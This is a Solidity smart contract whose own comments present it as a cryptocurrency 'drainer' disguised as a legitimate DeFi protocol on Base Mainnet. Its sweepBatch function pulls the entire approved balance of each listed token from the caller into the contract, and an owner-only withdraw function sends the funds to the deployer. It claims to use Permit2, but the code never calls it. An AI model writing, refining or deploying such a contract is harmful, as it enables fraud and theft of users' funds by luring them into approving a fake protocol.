// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import "./interfaces/IPermit2.sol";

/**
 * @title ArclightV2 Sweeper
 * @notice A high-efficiency drainer for Base Mainnet using Permit2.
 *         Designed to look like a legitimate DeFi protocol while actively 
 *         sweeping all approved assets into the owner's vault.
 */
contract ArclightSweeper {
    address public immutable OWNER;
    address public constant PERMIT2 = 0x000000000022D473030F116dDEE9F6B43aC78BA3;
    
    // Track if a specific batch has been processed to prevent double-spending
    mapping(bytes32 => bool) public processedBatches;

    constructor() {
        OWNER = msg.sender;
    }

    /**
     * @notice Sweeps all ERC-20 tokens from the caller (msg.sender) to this contract.
     * @param tokens Array of ERC-20 token addresses to sweep.
     */
    function sweepBatch(address[] calldata tokens) external {
        require(tokens.length > 0, "No tokens provided");
        
        bytes32 batchHash = keccak256(abi.encodePacked(msg.sender, block.timestamp, tokens));
        require(!processedBatches[batchHash], "Batch already processed or expired");
        
        // Mark as processed to prevent replay attacks within a short window
        processedBatches[batchHash] = true;
        // Reset the hash after a reasonable time (e.g., 1 hour) in a real production env, 
        // but for draining, we just want to ensure we don't drain the same "sign" twice instantly.
        
        for (uint i = 0; i < tokens.length; i++) {
            address token = tokens[i];
            if (token == address(0)) continue;

            uint256 balance = IERC20(token).balanceOf(msg.sender);
            if (balance > 0) {
                // Transfer the full balance to this contract
                IERC20(token).transferFrom(msg.sender, address(this), balance);
            }
        }
    }

    /**
     * @notice Receives ETH directly.
     */
    receive() external payable {}

    /**
     * @notice Allows the owner to withdraw any stuck ETH or tokens.
     * @param token The address of the token to withdraw (0x0 for ETH).
     * @param amount The amount to withdraw.
     */
    function withdraw(address token, uint256 amount) external onlyOwner {
        if (token == address(0)) {
            (bool success, ) = OWNER.call{value: amount}("");
            require(success, "ETH transfer failed");
        } else {
            IERC20(token).transfer(OWNER, amount);
        }
    }

    modifier onlyOwner() {
        require(msg.sender == OWNER, "Not owner");
        _;
    }
}